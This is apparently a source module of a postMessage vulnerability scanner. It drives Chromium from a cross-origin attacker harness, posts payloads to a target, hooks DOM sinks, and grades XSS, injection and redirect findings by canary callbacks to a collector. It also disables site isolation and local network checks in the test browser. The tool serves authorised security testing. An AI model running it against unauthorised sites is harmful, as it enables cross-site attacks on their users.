"""
Live confirmation in a real browser.

Static analysis produces candidates; this module turns them into evidence. A real
Chromium instance loads the target from a real cross-origin attacker page, the
crafted matrix is posted one message at a time, and instrumentation inside the
victim origin reports what actually happened:

  exec        - the injected canary ran (strongest signal: JS execution)
  beacon      - the canary reached the collector over the network
  dialog      - alert/confirm/prompt fired
  sink        - the canary string reached innerHTML / write / eval / srcdoc ...
  pollution   - Object.prototype was polluted
  navigation  - the frame navigated to the canary URL

It also performs runtime listener discovery: handlers registered dynamically
(SPA bundles, lazily injected SDKs) are captured with their source, which static
scanning of JS files alone will miss.
"""

from __future__ import annotations

import json
import re
from dataclasses import dataclass, field

from . import payloads as P
from . import utils as U

MARK = "PMHCANARY"

INSTRUMENT = r"""
(() => {
  const MARK = "%MARK%";
  const rep = (o) => { try { if (window.__pmh_report) window.__pmh_report(o); } catch (e) {} };
  const seen = new Set();

  // ---- runtime listener discovery -------------------------------------
  const origAdd = EventTarget.prototype.addEventListener;
  EventTarget.prototype.addEventListener = function (type, fn, opts) {
    try {
      if (String(type).toLowerCase() === "message" && fn) {
        const src = (typeof fn === "function" ? fn.toString() : String(fn)).slice(0, 20000);
        const key = src.slice(0, 300);
        if (!seen.has(key)) {
          seen.add(key);
          let stack = "";
          try { stack = (new Error()).stack.split("\n").slice(2, 6).join(" | "); } catch (e) {}
          rep({ kind: "listener", src: src, where: location.href, via: "addEventListener",
                stack: stack });
        }
      }
    } catch (e) {}
    return origAdd.apply(this, arguments);
  };
  try {
    const d = Object.getOwnPropertyDescriptor(Window.prototype, "onmessage") ||
              Object.getOwnPropertyDescriptor(window, "onmessage");
    if (d && d.set) {
      Object.defineProperty(window, "onmessage", {
        configurable: true,
        get() { return d.get ? d.get.call(window) : undefined; },
        set(fn) {
          try {
            const src = (typeof fn === "function" ? fn.toString() : String(fn)).slice(0, 20000);
            if (!seen.has(src.slice(0, 300))) {
              seen.add(src.slice(0, 300));
              rep({ kind: "listener", src: src, where: location.href, via: "onmessage" });
            }
          } catch (e) {}
          return d.set.call(window, fn);
        }
      });
    }
  } catch (e) {}

  // ---- sink instrumentation -------------------------------------------
  const hit = (sink, val) => {
    try {
      const s = typeof val === "string" ? val : String(val);
      if (s.indexOf(MARK) !== -1) {
        rep({ kind: "sink", sink: sink, sample: s.slice(0, 400), where: location.href });
      }
    } catch (e) {}
  };

  const wrapSetter = (proto, prop, label) => {
    try {
      const d = Object.getOwnPropertyDescriptor(proto, prop);
      if (!d || !d.set) return;
      Object.defineProperty(proto, prop, {
        configurable: true,
        enumerable: d.enumerable,
        get: d.get,
        set(v) { hit(label, v); return d.set.call(this, v); }
      });
    } catch (e) {}
  };
  wrapSetter(Element.prototype, "innerHTML", "innerHTML");
  wrapSetter(Element.prototype, "outerHTML", "outerHTML");
  if (window.HTMLIFrameElement) wrapSetter(HTMLIFrameElement.prototype, "srcdoc", "srcdoc");
  if (window.HTMLScriptElement) {
    wrapSetter(HTMLScriptElement.prototype, "src", "script.src");
    wrapSetter(HTMLScriptElement.prototype, "text", "script.text");
  }
  if (window.HTMLAnchorElement) wrapSetter(HTMLAnchorElement.prototype, "href", "anchor.href");

  const wrapCall = (obj, name, label) => {
    try {
      const orig = obj[name];
      if (typeof orig !== "function") return;
      obj[name] = function () {
        try { for (const a of arguments) hit(label, a); } catch (e) {}
        return orig.apply(this, arguments);
      };
    } catch (e) {}
  };
  wrapCall(document, "write", "document.write");
  wrapCall(document, "writeln", "document.writeln");
  wrapCall(Element.prototype, "insertAdjacentHTML", "insertAdjacentHTML");
  wrapCall(Element.prototype, "setAttribute", "setAttribute");
  wrapCall(window, "eval", "eval");
  wrapCall(window, "setTimeout", "setTimeout");
  wrapCall(window, "setInterval", "setInterval");
  wrapCall(window, "open", "window.open");
  try {
    const OF = window.Function;
    window.Function = function () {
      try { for (const a of arguments) hit("Function", a); } catch (e) {}
      return OF.apply(this, arguments);
    };
    window.Function.prototype = OF.prototype;
  } catch (e) {}

  // ---- dialogs ---------------------------------------------------------
  ["alert", "confirm", "prompt"].forEach((n) => {
    try {
      const o = window[n];
      window[n] = function (m) {
        rep({ kind: "exec", via: n, sample: String(m).slice(0, 300), where: location.href });
        return n === "confirm" ? true : (n === "prompt" ? "" : undefined);
      };
      window[n].__orig = o;
    } catch (e) {}
  });

  // ---- prototype pollution watch ---------------------------------------
  window.__pmhPollution = () => {
    const out = {};
    try {
      const probe = {};
      ["pmhPolluted", "innerHTML", "html", "template", "srcdoc", "src"].forEach((k) => {
        if (probe[k] !== undefined) out[k] = String(probe[k]).slice(0, 200);
      });
    } catch (e) {}
    return out;
  };

  // Navigation is watched from the Python side instead (Playwright's
  // `framenavigated`), which sees it whether or not this script is still alive
  // after the page has been navigated away.
  rep({ kind: "instrumented", where: location.href });
})();
"""

HARNESS = """<!doctype html><html lang="en"><head><meta charset="utf-8">
<title>pmhunter harness</title>
<style>body{font:13px monospace;background:#0d1117;color:#e6edf3;margin:0;padding:10px}
iframe{width:100%;height:70vh;border:1px solid #30363d;background:#fff}</style></head>
<body>
<div id="s">pmhunter confirmation harness</div>
<iframe id="victim" title="victim"></iframe>
<script>
window.__pmhReady = false;
window.__win = null;
function pmhFrame(url) {
  const f = document.getElementById('victim');
  window.__pmhReady = false;
  f.onload = () => { window.__pmhReady = true; };
  f.src = url;
  window.__win = null;
  return true;
}
function pmhPopup(url) {
  window.__win = window.open(url, 'pmh_victim', 'width=1000,height=700');
  window.__pmhReady = true;
  return !!window.__win;
}
function pmhTarget() {
  return window.__win || document.getElementById('victim').contentWindow;
}
function pmhInlineJson(v) {
  // a payload can contain "</scr"+"ipt>"; escaped here it cannot close the inner
  // script tag of a document this harness builds
  return JSON.stringify(v).split('<').join('\\u003c').split('>').join('\\u003e');
}
function pmhSend(data) {
  const w = pmhTarget();
  if (!w) return 'no-window';
  try { w.postMessage(data, '*'); return 'sent'; } catch (e) { return 'error: ' + e; }
}
function pmhSendNulledSource(data) {
  // post from a helper iframe that is removed immediately -> event.source === null
  const fr = document.createElement('iframe');
  fr.style.display = 'none';
  document.body.appendChild(fr);
  try {
    fr.contentWindow.__d = data;
    fr.contentWindow.eval('window.parent.pmhTarget().postMessage(window.__d, "*")');
  } catch (e) { fr.remove(); return 'error: ' + e; }
  fr.remove();
  return 'sent';
}
function pmhSendNullOrigin(payloads) {
  const f = document.createElement('iframe');
  f.sandbox = 'allow-scripts allow-popups';
  f.style = 'display:none';
  // JSON.parse, not an object literal: a "__proto__" key in a literal sets the
  // prototype, and postMessage's structured clone drops it - the pollution
  // payload would arrive as {}
  f.srcdoc = "<scr" + "ipt>var P=JSON.parse(" +
    pmhInlineJson(JSON.stringify(payloads)) + ");" +
    "var w=open(" + pmhInlineJson(window.__targetUrl || '') + ");" +
    "setTimeout(function(){P.forEach(function(p,i){setTimeout(function(){" +
    "try{w.postMessage(p,'*')}catch(e){}},i*250)})},2000);</scr" + "ipt>";
  document.body.appendChild(f);
  return 'armed';
}
</script></body></html>
"""


@dataclass
class Signal:
    kind: str
    detail: str = ""
    where: str = ""


# Payloads that prove *markup injection* without executing script: the callback
# is the browser fetching a URL out of markup the target origin parsed. A
# callback from one of these is NOT proof of XSS, and the report must not claim
# it is.
MARKUP_PAYLOAD_LABELS = {"img-load", "dangling-markup", "form-hijack", "base-hijack"}

# Payloads that carry a bare URL: nothing is injected and nothing executes, so a
# callback proves only that the target origin requested a URL the message chose
# (`window.open(d.url)`, `fetch(d.url)`, a storage value something later loads).
# They used to sit in the markup set, which is the only reason they were kept
# out of CONFIRMED - and it filed them under "markup injection is proven"
# instead, about a payload that injected no markup at all.
URL_PAYLOAD_LABELS = {"external-redirect", "marker"}

# everything a callback alone cannot promote to script execution
MARKUP_ONLY_LABELS = MARKUP_PAYLOAD_LABELS | URL_PAYLOAD_LABELS


def label_family(label: str, wanted: set) -> bool:
    """Is any segment of this payload label in `wanted`?

    Labels nest - `string:img-load`, `delim:render:marker`,
    `external-redirect:payload.url` - and reading only the first segment
    (`label.split(":")[0]`) answered "which payload is this?" differently from
    `analyzer.payload_family`, which has always read every segment. The two
    disagreed exactly where it costs most: a markup-only payload sent over a
    string or delimited protocol came back `string:img-load`, matched nothing
    here, and a network callback from markup that merely *parsed* was graded
    CONFIRMED - script execution proven, on a payload that cannot execute.
    """
    return any(seg in wanted for seg in (label or "").split(":"))

# The floor on how often one confirmation will put a navigated-away victim back.
# The real budget is one re-arm per payload (`_rearm_budget`): the matrix is
# finite, so that is the natural bound, and a fixed six was not a safety limit
# but a way to lose findings. A handler with a navigation sink fires on a payload
# that missed its key too - `location.href = d.url` with `d.url` undefined sends
# the victim to `/undefined` - so six wrong keys spent the whole budget and every
# payload after them, including the one that proves the bug, landed on a document
# with no handler.
_MAX_REARMS = 6


def _rearm_budget(message_count: int) -> int:
    """How many times this finding may put its victim back."""
    return max(_MAX_REARMS, int(message_count or 0))


@dataclass
class MessageResult:
    label: str
    payload: str = ""
    signals: list = field(default_factory=list)

    @property
    def verdict(self) -> str:
        kinds = {s.kind for s in self.signals}
        if kinds & {"exec", "dialog", "pollution"}:
            return "CONFIRMED"
        # every segment of the label, not just the first - see `label_family`
        markup_only = label_family(self.label, MARKUP_ONLY_LABELS)
        if "beacon" in kinds and not markup_only:
            # the canary itself ran and called home: script execution
            return "CONFIRMED"
        # A navigation outranks a markup-only beacon, because the beacon *is* that
        # navigation: `external-redirect` puts the collector URL in a navigation
        # sink, the browser's request event records a beacon and the frame event
        # records the navigation. Reading the beacon first graded an open redirect
        # as CONFIRMED-INJECTION, and the submission draft then told the program
        # "markup injection is proven" about a payload that injected no markup.
        if "navigation" in kinds:
            # the victim left its origin for one the message named: a real
            # redirect, and nothing more - claiming execution here would be the
            # inflation this grading exists to prevent
            return "CONFIRMED-REDIRECT"
        if "beacon" in kinds and label_family(self.label, MARKUP_PAYLOAD_LABELS):
            # markup-only payload: the target origin parsed attacker markup and
            # fetched from it. Injection is proven, execution is not.
            return "CONFIRMED-INJECTION"
        if "beacon" in kinds:
            # A bare URL the message carried was requested by the target origin -
            # `window.open(d.url)`, `fetch(d.url)`. Nothing was injected and
            # nothing ran, so neither of the two verdicts above is honest: one
            # claims markup injection about a payload with no markup in it (the
            # report said so in as many words, and blamed a CSP the page did not
            # even send), the other claims execution. This is the thing that was
            # actually observed.
            return "CONFIRMED-REQUEST"
        if "sink" in kinds:
            return "REACHED-SINK"
        return "NO-SIGNAL"


@dataclass
class ConfirmReport:
    target: str = ""
    delivery: str = "iframe"
    listener_fid: str = ""
    runtime_listeners: list = field(default_factory=list)
    results: list = field(default_factory=list)
    error: str = ""
    note: str = ""
    # False when the attacker harness itself never loaded, so nothing was
    # actually tested; that must never be reported as a clean target
    harness_ok: bool = True

    @property
    def confirmed(self):
        return [r for r in self.results if r.verdict == "CONFIRMED"]

    @property
    def injections(self):
        """Markup injection proven, script execution not (typically a strict CSP)."""
        return [r for r in self.results if r.verdict == "CONFIRMED-INJECTION"]

    @property
    def redirects(self):
        """The victim was navigated off its origin to a URL the message carried."""
        return [r for r in self.results if r.verdict == "CONFIRMED-REDIRECT"]

    @property
    def requests(self):
        """The target origin requested a URL the message supplied - nothing more."""
        return [r for r in self.results if r.verdict == "CONFIRMED-REQUEST"]

    @property
    def reached(self):
        return [r for r in self.results if r.verdict == "REACHED-SINK"]

    @property
    def evidence(self):
        return (self.confirmed or self.injections or self.redirects
                or self.requests or self.reached)

    @property
    def verdict(self) -> str:
        if not self.harness_ok:
            return "ERROR"
        if self.confirmed:
            return "CONFIRMED"
        if self.injections:
            return "CONFIRMED-INJECTION"
        if self.redirects:
            return "CONFIRMED-REDIRECT"
        if self.requests:
            return "CONFIRMED-REQUEST"
        if self.reached:
            return "REACHED-SINK"
        return "NOT-CONFIRMED"


def _wire_arg(value) -> dict:
    """Wrap a materialised payload for the JSON-text send path.

    `raw` marks a payload that is already the string the handler expects (a JSON
    protocol or a delimited string); everything else is JSON text the page parses
    back into an object before posting it.
    """
    if isinstance(value, str):
        return {"raw": True, "text": value}
    return {"raw": False, "text": json.dumps(value, ensure_ascii=False, default=str)}


def available() -> bool:
    try:
        import playwright  # noqa: F401
        return True
    except Exception:
        return False


# The browser or the driver behind it is gone - not the page under test. These
# are transport deaths: the Playwright node process exited, Chromium crashed or
# was killed (an antivirus does this), and every later call fails the same way
# until a new browser is launched. They are told apart from ordinary page errors
# because the cure is different - one costs a restart, the other is just what
# the finding under test did.
_DEAD_MARKERS = (
    "connection closed",
    "connection already closed",
    "browser has been closed",
    "browser closed",
    "browser has crashed",
    "target crashed",
    "target closed",
    "page crashed",
    "driver",
    "pipe closed",
    "playwright has been closed",
    "has been closed",
)


def _looks_dead(exc: object) -> bool:
    """Does this exception mean the browser is gone, rather than the page?"""
    text = str(exc or "").lower()
    return any(m in text for m in _DEAD_MARKERS)


def _not_tested(target: str, delivery: str, fid: str, why: str) -> "ConfirmReport":
    """A finding the browser never got to. Not a negative result about it.

    `harness_ok=False` is what makes the verdict ERROR, and ERROR is what the
    run counts as NOT TESTED and refuses to print as a quiet clean result. A
    report carrying only `error` still grades NOT-CONFIRMED, which would file
    a browser crash under "this handler is fine".
    """
    return ConfirmReport(target=target, delivery=delivery, listener_fid=fid,
                         error=U.clamp(why, 300), harness_ok=False)


class Confirmer:
    """Drives Chromium for discovery and confirmation."""

    def __init__(self, collector: str = "", headless: bool = True, slowmo: int = 0,
                 timeout: int = 20000, proxy: str = "", settle_ms: int = 350,
                 storage_state: str = "", extra_headers: dict | None = None,
                 recycle: bool = True, credentials: dict | None = None,
                 scope: object = (), max_restarts: int = 5,
                 restart_every: int = 40):
        self.collector = collector.rstrip("/")
        self.headless = headless
        self.slowmo = slowmo
        self.timeout = timeout
        self.proxy = proxy
        self.settle_ms = settle_ms
        self.storage_state = storage_state
        self.extra_headers = extra_headers or {}
        # Credential-shaped headers are NOT context-level headers. A browser
        # context applies extra_http_headers to every request it makes, and a
        # victim page pulls in analytics, fonts, CDNs and ad frames - so the
        # hunter's Authorization/Cookie went to all of them. The HTTP layer has
        # held credentials to the target's registrable domain since the first
        # hardening pass (rule 1); the browser phase quietly did not, which made
        # it the way a session leaves scope. They are attached per request here,
        # by the same registrable-domain test.
        self.credentials = dict(credentials or {})
        self.scope = {U.registrable_hint(h) for h in (scope or []) if h}
        self._creds_warned: set = set()
        # One confirmation at a time: every window this one opened is torn down
        # before the next finding starts, so a headful run never stacks browser
        # windows on the hunter's desktop and a popup from finding A cannot leak
        # a signal into finding B.
        self.recycle = recycle
        self._pw = None
        self.browser = None
        self.context = None
        # A long queue kills browsers. Over a few hundred findings the node
        # driver or Chromium itself goes away - it crashes, it runs out of
        # handles, an antivirus takes it - and every call after that fails with
        # "Connection closed while reading from the driver". That used to end
        # the whole run: one dead browser at finding 150 discarded 149 answers
        # and printed "no confirmed findings", which reads exactly like a clean
        # target. So the browser is supervised: a death costs a restart and the
        # one finding that was in flight, never the run, and when the restarts
        # are spent the rest of the queue is reported NOT TESTED by name.
        self.max_restarts = max(0, int(max_restarts))
        # Restart the browser every N findings even while it is healthy. The
        # leak that kills it builds up over a long run, so retiring the process
        # before it dies is cheaper than recovering from the death.
        self.restart_every = max(0, int(restart_every))
        self.restarts = 0
        self.steps = 0
        # set once the browser cannot be brought back: the caller stops asking
        self.dead = False
        self.dead_reason = ""
        # how many canary callbacks the browser tried to send to the collector,
        # across the whole run - the denominator for "did any of them land?"
        self.beacon_attempts = 0
        self._events: list = []
        self._label = ""
        # safe label -> the payload label it was built from, longest first so a
        # label that is a prefix of another does not steal its events
        self._safe_labels: list = []
        self._label_of_safe: dict = {}
        # the victim document under test, and the URL a payload navigated it to
        self._victim_url = ""
        self._victim_lost = ""
        self._harness_url = ""
        self._harness_frame = None
        # the window the victim was opened in, for popup delivery - see
        # `_is_victim_frame`; None means the victim is a frame of the harness
        self._victim_page = None

    # ------------------------------------------------------------------
    def __enter__(self):
        self._launch()
        if not self.recycle:
            self._open_context()
        return self

    def _launch(self):
        """Start the driver and the browser. Raises if Chromium will not come up."""
        from playwright.sync_api import sync_playwright
        self._pw = sync_playwright().start()
        # Local Network Access (the old Private Network Access) is what stops a
        # public https victim from calling back into http://127.0.0.1, which is
        # where the collector lives. Enforcement is off by default in the
        # Chromium Playwright ships today - measured on 151.0.7922.34, an https
        # victim framed by the loopback harness beacons through and the hit is
        # recorded - but it is being rolled out, and when it lands the tool's own
        # evidence would silently stop arriving. This is our browser, driven
        # against a target we are already allowed to test, so the checks come off
        # here rather than leaving the run at the mercy of a Chromium version.
        # Nothing about the target's own security posture is relaxed: the frame
        # and site-isolation flags below are unchanged, and a hunter's everyday
        # browser is untouched.
        #
        # `--disable-web-security=0` used to sit in this list, put there to say
        # "leave web security on". It does not say that: Chromium reads the
        # presence of the switch, never its value, so the flag turned the same
        # origin policy OFF for the whole confirmation run. That is a browser
        # the evidence cannot be trusted in - a cross-origin read the target's
        # own policy forbids succeeds here, and the run would call a bug proven
        # that no real browser reproduces. The switch is simply gone; what the
        # comment always claimed is now what happens.
        launch = {"headless": self.headless, "slow_mo": self.slowmo,
                  "args": ["--disable-features=IsolateOrigins,site-per-process,"
                           "LocalNetworkAccessChecks,"
                           "PrivateNetworkAccessSendPreflights,"
                           "PrivateNetworkAccessRespectPreflightResults"]}
        if self.proxy:
            launch["proxy"] = {"server": self.proxy}
        self.browser = self._pw.chromium.launch(**launch)
        return self.browser

    def __exit__(self, *exc):
        self._teardown()
        return False

    # ------------------------------------------------------------------
    # browser supervision
    # ------------------------------------------------------------------
    def _teardown(self):
        """Put the current browser down. Every step is allowed to fail.

        This runs on the way out of a healthy run and on the way out of a dead
        one, where the driver pipe is already broken and each of these calls
        raises - so none of them may be load-bearing.
        """
        try:
            self._close_context()
        except Exception:
            self.context = None
        try:
            if self.browser is not None:
                self.browser.close()
        except Exception:
            pass
        self.browser = None
        try:
            if self._pw is not None:
                self._pw.stop()
        except Exception:
            pass
        self._pw = None

    def connected(self) -> bool:
        """Is there a live browser to drive?

        A browser object that does not report its connection state is taken at
        its word and treated as live. Only Playwright's Browser has
        `is_connected`; anything else here is a stand-in the caller installed
        directly (the tests drive `_ensure_context` against one), and launching
        a real Chromium underneath it would be the opposite of what it is for.
        """
        if self.browser is None:
            return False
        probe = getattr(self.browser, "is_connected", None)
        if probe is None:
            return True
        try:
            return bool(probe())
        except Exception:
            return False

    def restart(self, reason: str = "") -> bool:
        """Replace the browser. Returns False once it cannot be replaced.

        A run gets a fixed number of these. Without a budget a browser that
        cannot start at all - Chromium uninstalled mid-run, no memory left -
        would be relaunched once per remaining finding, and a 208-finding queue
        would spend minutes failing the same way 208 times before saying so.
        """
        if self.dead:
            return False
        if self.restarts >= self.max_restarts:
            self.dead = True
            self.dead_reason = (reason or "the browser died") + \
                f" - and the restart budget ({self.max_restarts}) is spent"
            return False
        self.restarts += 1
        self._teardown()
        try:
            self._launch()
        except Exception as exc:
            self.dead = True
            self.dead_reason = f"browser restart failed: {U.clamp(str(exc), 200)}"
            return False
        if not self.recycle:
            # the caller asked for one long-lived window; it died with the
            # browser, so the replacement needs its own
            try:
                self._open_context()
            except Exception as exc:
                self.dead = True
                self.dead_reason = f"browser restarted but no context: {U.clamp(str(exc), 200)}"
                return False
        return True

    def _step_begin(self, what: str) -> str:
        """Health gate run before each finding. Returns "" when good to go.

        Two jobs, and both are about the *next* finding rather than the last
        one: retire a browser that has done enough work, and replace one that
        is already gone so the finding is not spent discovering that.
        """
        if self.dead:
            return self.dead_reason or "the browser is gone"
        if self.restart_every and self.steps and self.steps % self.restart_every == 0 \
                and self.connected():
            U.dbg(f"retiring the browser after {self.steps} step(s) - a long queue "
                  f"outlives one Chromium")
            self._teardown()
            try:
                self._launch()
                if not self.recycle:
                    self._open_context()
            except Exception as exc:
                # a scheduled retirement that cannot come back is a death like
                # any other, and goes through the same budget
                return "" if self.restart(f"scheduled restart failed: {exc}") \
                    else (self.dead_reason or str(exc))
        if not self.connected():
            U.warn(f"the browser is gone before {what} - restarting it")
            if not self.restart("the browser was gone before " + what):
                return self.dead_reason or "the browser is gone"
        return ""

    # ------------------------------------------------------------------
    # window lifecycle
    # ------------------------------------------------------------------
    def _open_context(self):
        ctx_args = {"ignore_https_errors": True,
                    "viewport": {"width": 1280, "height": 800}}
        if self.storage_state:
            ctx_args["storage_state"] = self.storage_state
        if self.extra_headers:
            ctx_args["extra_http_headers"] = self.extra_headers
        self.context = self.browser.new_context(**ctx_args)
        self.context.set_default_timeout(self.timeout)
        if self.credentials:
            # only installed when there is something to protect, so the ordinary
            # run pays no interception cost at all
            self.context.route("**/*", self._attach_credentials)
        self.context.expose_binding("__pmh_report", self._on_report)
        self.context.add_init_script(INSTRUMENT.replace("%MARK%", MARK))
        self.context.on("request", self._on_request)
        self.context.on("page", self._wire_page)
        self._events = []
        return self.context

    def _attach_credentials(self, route, request):
        """Add the hunter's credentials to in-scope requests only, then continue.

        An empty scope means no target host was known, and then nothing gets the
        credentials - failing closed is the only safe reading of "which domain do
        these belong to?".
        """
        headers = None
        try:
            host = U.host_of(request.url)
            if self.scope and U.registrable_hint(host) in self.scope:
                headers = {**request.headers, **self.credentials}
            elif host and host not in self._creds_warned:
                self._creds_warned.add(host)
                U.dbg(f"credentials withheld from out-of-scope host {host}")
        except Exception:
            headers = None
        try:
            route.continue_(headers=headers) if headers else route.continue_()
        except Exception:
            try:
                route.abort()
            except Exception:
                pass

    def _ensure_context(self):
        if not self.connected():
            # the browser died between findings; a context cannot be opened on
            # a closed driver, and `new_context` raising here is what used to
            # take the whole run down
            if not self.restart("the browser was gone when a context was needed"):
                raise RuntimeError(self.dead_reason or "the browser is gone")
            self.context = None
        if self.context is None:
            self._open_context()
        return self.context

    def _close_pages(self):
        """Close every window this run left behind - popups included.

        `pmhPopup`, `pmhSendNullOrigin` and any `window.open` a payload reaches
        create pages the harness page does not own; closing only the harness page
        leaves them alive for the rest of the scan.
        """
        if self.context is None:
            return
        try:
            pages = list(self.context.pages)
        except Exception:
            return
        for p in pages:
            try:
                p.close()
            except Exception:
                pass

    def _close_context(self):
        if self.context is None:
            return
        self._close_pages()
        try:
            self.context.close()
        except Exception:
            pass
        self.context = None
        self._events = []

    def _finish_step(self):
        """End of one confirmation: nothing stays open for the next one."""
        self._close_pages()
        if self.recycle:
            self._close_context()

    # ------------------------------------------------------------------
    def _on_report(self, source, payload):
        try:
            payload = dict(payload or {})
        except Exception:
            payload = {"kind": "unknown"}
        payload["_label"] = self._label
        self._events.append(payload)
        return True

    def _on_request(self, request):
        if self.collector and request.url.startswith(self.collector) and "/hit" in request.url:
            # The attempt is the evidence - it fires whether or not the request
            # is allowed out, which is why a blocked callback never costs a
            # verdict. Counting them separately lets the run tell the difference
            # between "no callback was ever fired" and "callbacks were fired and
            # none arrived", instead of guessing at a browser policy up front.
            self.beacon_attempts += 1
            self._events.append({"kind": "beacon", "url": request.url, "_label": self._label})

    def _wire_page(self, page):
        page.on("dialog", self._on_dialog)
        page.on("pageerror", lambda e: U.dbg(f"pageerror: {e}"))
        page.on("framenavigated", self._on_framenavigated)

    def _on_framenavigated(self, frame):
        """A payload that navigates the victim is evidence - and a lost victim.

        `location.href = data.url` sends the frame somewhere else. Two things
        follow, and the confirmer used to do neither: the navigation itself is
        the proof for a navigation sink, and the handler under test is gone, so
        every remaining payload in the matrix lands on a page that has no
        listener. A matrix of forty stops testing at whichever payload navigated
        first, and the run reports "no signal" for a handler it never finished
        exercising.
        """
        try:
            url = frame.url or ""
        except Exception:
            return
        low = url.lower()
        # Only the harness plumbing is skipped. Skipping *every* non-http URL
        # swallowed a real navigation: `location.href = "data:text/html,…"` does
        # move the victim, and because the early return fired before the
        # lost-victim bookkeeping below, it was never re-armed - so every payload
        # after that one was posted at a `data:` document with no handler. On the
        # CSP lab that cost a navigation finding its entire matrix: 19 messages,
        # zero signals, on a handler the plain run confirms.
        if low.startswith("about:") or not url:
            return
        if url == self._harness_url or frame is self._harness_frame:
            return
        # Only the victim document's own navigation is a navigation *of the
        # target*. A window a payload opened (`window.open(d.url)`) and a
        # subframe of the victim that loaded an attacker URL are both real
        # sink reaches, but neither one took the target off its origin - and
        # grading them as redirects, or as a lost victim to be re-armed, says
        # something the browser did not see. The beacon still records that the
        # URL was requested, which is what actually happened.
        is_victim = self._is_victim_frame(frame)
        http = low.startswith(("http://", "https://"))
        if not is_victim:
            if MARK in url or (self.collector and url.startswith(self.collector)
                               and "/hit" in url):
                self._events.append({"kind": "sink", "sink": "window/frame opened",
                                     "sample": url[:300], "_label": self._label})
            return
        if http and self.collector and url.startswith(self.collector) and "/hit" in url:
            # left the target origin for one the attacker supplied: a redirect
            self._events.append({"kind": "navigation", "url": url, "_label": self._label})
        elif not http and MARK in url:
            # `data:` / `blob:` - an opaque origin built out of the message
            # itself. The victim left its own origin for content the payload
            # carried: the navigation sink firing, and nothing more than that.
            self._events.append({"kind": "navigation", "url": url[:300],
                                 "sample": url[:300], "_label": self._label})
        elif http and MARK in url:
            # the message data steered the navigation, but it stayed on the
            # target's own origin (`location.href = "<payload>"` resolves to a
            # relative path). The handler's navigation sink is reached and that
            # is worth reporting - it is not a redirect and it is not execution,
            # so it must not be graded as either.
            self._events.append({"kind": "sink", "sink": "location (same-origin)",
                                 "sample": url[:300], "_label": self._label})
        if self._victim_url and url.split("#")[0] != self._victim_url.split("#")[0]:
            self._victim_lost = url

    def _is_victim_frame(self, frame) -> bool:
        """Is this frame the document under test?

        A page under test has frames of its own (the lab's own child.html is
        one), and treating every subframe navigation as the victim's reloads the
        target on each of them - six wasted re-arms per finding, and the payload
        after each one posted into a page still loading.

        A top-level window is trickier: with popup delivery the victim *is* one,
        but so is the null-origin sender's sandboxed popup and so is every window
        a payload opens. Reading "top-level and not the harness" as the victim
        graded `window.open(d.url)` as the target navigating off its own origin.
        The popup this run opened is remembered instead.
        """
        try:
            parent = frame.parent_frame
        except Exception:
            return False
        if parent is not None:
            return parent is self._harness_frame
        if frame is self._harness_frame:
            return False
        if self._victim_page is None:
            # iframe delivery: the victim is a child frame, so a top-level
            # window is something a payload opened
            return False
        try:
            return frame.page is self._victim_page
        except Exception:
            return False

    def _on_dialog(self, dialog):
        self._events.append({"kind": "dialog", "sample": dialog.message[:300],
                             "_label": self._label})
        try:
            dialog.dismiss()
        except Exception:
            pass

    # ------------------------------------------------------------------
    _BEACON_LABEL_RE = re.compile(r"[?&]label=([^&]*)")

    def event_label(self, ev) -> str:
        """The label of the payload that really produced this event.

        A sink that re-renders, a beacon that takes a moment on the wire and a
        settle window that ends early all deliver an event after the next payload
        has been sent - and `self._label` at that moment names the wrong one. The
        canary carries its own label (in the beacon query string, and in the
        `sample` of an exec/sink report), so the event can say who it belongs to.
        Getting this wrong is not cosmetic: a beacon from a markup-only payload
        credited to an `onerror` payload turns proven markup injection into a
        claim of script execution.
        """
        url = ev.get("url") or ""
        m = self._BEACON_LABEL_RE.search(url)
        if m:
            return m.group(1)
        sample = ev.get("sample") or ""
        if sample:
            for safe in self._safe_labels:
                if safe and safe in sample:
                    return safe
        return ev.get("_label", "")

    def _drain(self):
        ev, self._events = self._events, []
        return ev

    # ------------------------------------------------------------------
    def discover(self, target: str):
        """Runtime listener discovery, with the browser supervised around it.

        Discovery drives the target's own page with all of its script running,
        which is the part of the run most likely to take the browser down - and
        it runs before confirmation, so a death here used to mean the queue that
        followed was never attempted.
        """
        blocked = self._step_begin(f"runtime discovery on {target}")
        if blocked:
            U.warn(f"runtime discovery skipped for {target}: {blocked}")
            return []
        self.steps += 1
        for attempt in (1, 2):
            try:
                return self._discover_once(target)
            except Exception as exc:
                if attempt == 2 or not _looks_dead(exc):
                    raise
                U.warn(f"browser died during runtime discovery on {target} "
                       f"({U.clamp(str(exc), 120)}) - restarting and retrying once")
                if not self.restart(f"the browser died during discovery on {target}"):
                    raise
        return []

    def _discover_once(self, target: str):
        """Load the target directly and return runtime-registered message handlers."""
        self._ensure_context()
        page = self.context.new_page()
        self._wire_page(page)
        listeners = []
        try:
            page.goto(target, wait_until="domcontentloaded", timeout=self.timeout)
            page.wait_for_timeout(2500)
            try:
                page.mouse.move(200, 200)
                page.mouse.wheel(0, 400)
                page.wait_for_timeout(800)
            except Exception:
                pass
        except Exception as exc:
            # A navigation that fails is the target's business and discovery
            # goes on with whatever was captured. A browser that went away is
            # not: swallowing it here returns an empty handler list that reads
            # as "this page registers nothing", on a page nothing ever loaded.
            if _looks_dead(exc) and not self.connected():
                try:
                    page.close()
                except Exception:
                    pass
                raise
            U.warn(f"runtime discovery failed for {target}: {U.clamp(str(exc), 140)}")
        for ev in self._drain():
            if ev.get("kind") == "listener":
                listeners.append({"src": ev.get("src", ""), "via": ev.get("via", ""),
                                  "where": ev.get("where", ""), "stack": ev.get("stack", "")})
        try:
            page.close()
        except Exception:
            pass
        self._finish_step()
        # de-duplicate by body
        out, seen = [], set()
        for l in listeners:
            k = U.sha1(l["src"][:600])
            if k not in seen:
                seen.add(k)
                out.append(l)
        return out

    # ------------------------------------------------------------------
    def _pages(self) -> list:
        try:
            return list(self.context.pages) if self.context is not None else []
        except Exception:
            return []

    def _arm_victim(self, page, target: str, delivery: str) -> bool:
        """Put the victim document in place and wait for it to be ready."""
        self._victim_lost = ""
        if delivery == "popup":
            # Which window is the victim has to be known, not guessed from "a
            # top-level page that is not the harness": the null-origin sender
            # opens one, and a payload reaching `window.open()` opens one too.
            before = self._pages()
            ok = page.evaluate("u => pmhPopup(u)", target)
            page.wait_for_timeout(2500)
            fresh = [p for p in self._pages() if p not in before]
            if fresh:
                self._victim_page = fresh[-1]
            return bool(ok)
        # iframe delivery: the victim is the harness page's child frame, and any
        # top-level window that appears is something a payload opened
        self._victim_page = None
